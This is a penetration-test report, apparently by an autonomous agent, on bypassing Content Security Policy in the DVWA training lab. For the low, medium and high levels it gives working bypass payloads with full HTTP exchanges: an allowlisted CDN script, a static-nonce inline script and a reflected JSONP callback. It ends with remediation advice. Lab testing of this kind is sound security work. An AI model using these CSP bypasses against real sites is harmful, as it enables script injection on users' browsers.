# Penetration Test Report — DVWA CSP Bypass, All Security Levels

Date: 2026-08-18
Tester: ultron (autonomous offensive-security agent)
Engagement path: engagements/dvwa/csp-bypass/

## 1. Target & scope

- Target: DVWA (Damn Vulnerable Web Application) on the owner-authorized local XAMPP deployment
- Base URL or endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/
- Module tested: /dvwa/vulnerabilities/csp/
- Difficulty levels tested: low, medium, high, impossible
- Authorization: owner-directed testing against the owner’s DVWA lab
- Traffic routing: all HTTP requests sent through the Burp proxy from Kali (`http://[REDACTED_INTERNAL_IP]:8080`)
- Evidence method: verbatim HTTP Request/Response snippets and live source-code excerpts from the DVWA tree

## 2. Summary

The CSP module was vulnerable at low, medium, and high for three different reasons: an over-broad trusted-script allowlist, a static reusable nonce, and an attacker-controlled same-origin JSONP callback. The impossible level removed the JSONP reflection path and closed the tested bypass route.

Result by level or outcome:
- Low: vulnerable — trusted third-party script origin can be injected
- Medium: vulnerable — static nonce allows attacker inline script
- High: vulnerable — attacker-controlled JSONP callback becomes same-origin script gadget
- Impossible: blocked — callback is fixed and no longer attacker-controlled

Plain-English summary:
- CSP was present at every level, but insecure implementation details made it ineffective.
- The strongest lesson is that a policy header cannot compensate for reflecting attacker-controlled script behavior into trusted execution paths.

Overall conclusion:
- Low, medium, and high each fail for a different CSP implementation mistake.
- Impossible is the first level that removes the tested execution gadget rather than only describing a policy.

Overall severity / risk:
- Overall: medium

## 3. Methodology

This engagement followed a standard sequence:
1. Confirm authorization and scope
2. Run pre-flight checks
3. Authenticate and set the relevant security level
4. Review the live source code for the exact path under test
5. Exercise normal input behavior
6. Submit exact payloads through the real application flow
7. Capture proof as:
   - verbatim HTTP Request/Response snippets
   - source-code excerpts from the live DVWA files
8. Write findings immediately into findings.md and the report

Shared workflow / setup details:
- Logged in as `admin / password`.
- Switched levels through `security.php`.
- Used proxied POSTs and direct same-origin script-endpoint requests to prove the active CSP behavior.

Representative command pattern:

```bash
curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa.jar -X POST "http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/csp/" --data-urlencode 'include=<payload>'
```

## 4. Cross-level comparison

| Level | Input location | Real weakness | Result |
|---|---|---|---|
| low | `include` form field | attacker chooses trusted third-party script URL | bypass works |
| medium | `include` form field | static CSP nonce reused in reflected HTML | bypass works |
| high | same-origin JSONP endpoint | callback parameter reflected into script | bypass works |
| impossible | same-origin JSONP endpoint | callback hardcoded | tested bypass fails |

## 5. Detailed findings by difficulty

### 5.1 LOW — Third-party allowlist defeats the CSP
Plain-English explanation:
- The page lets the attacker choose a script URL, and the CSP already trusts third-party CDNs that can host attacker-controlled files.

HTTP Request
```http
POST /dvwa/vulnerabilities/csp/?proof=csplow20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=rm8q5ipk3uebml629m5s0a7c9o; security=low
Content-Type: application/x-www-form-urlencoded

include=https%3A%2F%2Fcdn.jsdelivr.net%2Fgh%2Fdigininja%2Fcsp_bypass%2Falert.js
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Security-Policy: script-src 'self' https://pastebin.com hastebin.com www.toptal.com example.com code.jquery.com https://ssl.google-analytics.com unpkg.com cdn.jsdelivr.net digi.ninja ;
...
<script src='https://cdn.jsdelivr.net/gh/digininja/csp_bypass/alert.js'></script>
```

Why this exchange proves the finding:
- The server reflected the attacker-selected jsDelivr URL into a script tag while the CSP explicitly allowed that origin.

Vulnerable code
```php
$headerCSP = "Content-Security-Policy: script-src 'self' ... unpkg.com cdn.jsdelivr.net digi.ninja ;";
...
<script src='" . $_POST['include'] . "'></script>
```

Why it is vulnerable:
- CSP trusts an origin that the attacker can use, and the page directly reflects attacker-controlled script URLs.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\csp\source\low.php`

Impact
- Arbitrary script execution is possible through an allowed third-party source.

### 5.2 MEDIUM — Static nonce allows inline script injection
Plain-English explanation:
- The page reflects raw attacker HTML, and the CSP nonce is fixed and guessable because it is hardcoded.

HTTP Request
```http
POST /dvwa/vulnerabilities/csp/?proof=cspmed20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=rm8q5ipk3uebml629m5s0a7c9o; security=medium
Content-Type: application/x-www-form-urlencoded

include=%3Cscript+nonce%3D%22TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA%3D%22%3Edocument.body.dataset.csp%3D%27medium%27%3C%2Fscript%3E
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Security-Policy: script-src 'self' 'unsafe-inline' 'nonce-TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=';
...
<script nonce="TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=">document.body.dataset.csp='medium'</script>
```

Why this exchange proves the finding:
- The attacker’s script was reflected with the exact nonce value that the CSP allows.

Vulnerable code
```php
$headerCSP = "Content-Security-Policy: script-src 'self' 'unsafe-inline' 'nonce-TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=';";
...
$page['body'] .= "\n\t" . $_POST['include'] . "\n";
```

Why it is vulnerable:
- A nonce only helps if it is fresh and unpredictable; this one is static and reused on attacker-controlled markup.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\csp\source\medium.php`

Impact
- Inline attacker JavaScript can satisfy the CSP and execute.

### 5.3 HIGH — Same-origin JSONP callback is attacker-controlled
Plain-English explanation:
- The policy allows only same-origin scripts, but the application exposes a same-origin JSONP endpoint that reflects any callback name.

HTTP Request
```http
GET /dvwa/vulnerabilities/csp/source/jsonp.php?callback=jsonpCb20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Connection: keep-alive
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8

jsonpCb20260818({"answer":"15"})
```

Why this exchange proves the finding:
- The endpoint reflected the supplied callback directly into executable script syntax.

Vulnerable code
```php
$callback = $_GET['callback'];
...
echo $callback . "(".json_encode($outp).")";
```
```javascript
s.src = "source/jsonp.php?callback=solveSum";
```

Why it is vulnerable:
- JSONP converts data into script, so attacker-controlled callback names become a same-origin code-execution primitive.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\csp\source\jsonp.php`
- `D:\xampp\htdocs\dvwa\vulnerabilities\csp\source\high.js`

Impact
- Restrictive same-origin CSP is bypassed through a trusted same-origin script gadget.

### 5.4 IMPOSSIBLE — Fixed callback closes the tested bypass
Plain-English explanation:
- The endpoint no longer reflects attacker input into the script wrapper.

HTTP Request
```http
GET /dvwa/vulnerabilities/csp/source/jsonp_impossible.php?callback=ignored20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Connection: keep-alive
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8

solveSum ({"answer":"15"})
```

Why this exchange proves the remediation:
- The attacker-controlled callback was ignored and the response stayed fixed.

Relevant code (defensive path)
```php
$outp = array ("answer" => "15");
echo "solveSum (".json_encode($outp).")";
```

Why it is not vulnerable:
- The response no longer reflects attacker input into executable script syntax.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\csp\source\jsonp_impossible.php`

Impact
- The tested JSONP reflection path no longer works.

## 6. Objective / outcome

- Objective: determine whether each CSP implementation can still be bypassed to reach JavaScript execution.
- Outcome:
  - low vulnerable
  - medium vulnerable
  - high vulnerable
  - impossible blocked for the tested path

## 7. Remediation

### Priority 1 — remove attacker-controlled script selection and reflection
Do not reflect arbitrary script URLs or raw script-capable HTML into the page.

### Priority 2 — use strict CSP hygiene
Use minimal trusted origins and generate unpredictable per-response nonces.

### Priority 3 — eliminate JSONP
Return plain JSON instead of executable callback wrappers.

## 8. Evidence index

- [low/findings.md](low/findings.md)
- [medium/findings.md](medium/findings.md)
- [high/findings.md](high/findings.md)
- [impossible/findings.md](impossible/findings.md)

## 9. Conclusion

This CSP lab demonstrates that policy presence is not the same as policy effectiveness. Low, medium, and high all fail for different implementation reasons, while the impossible level closes the tested path by removing attacker-controlled callback reflection.
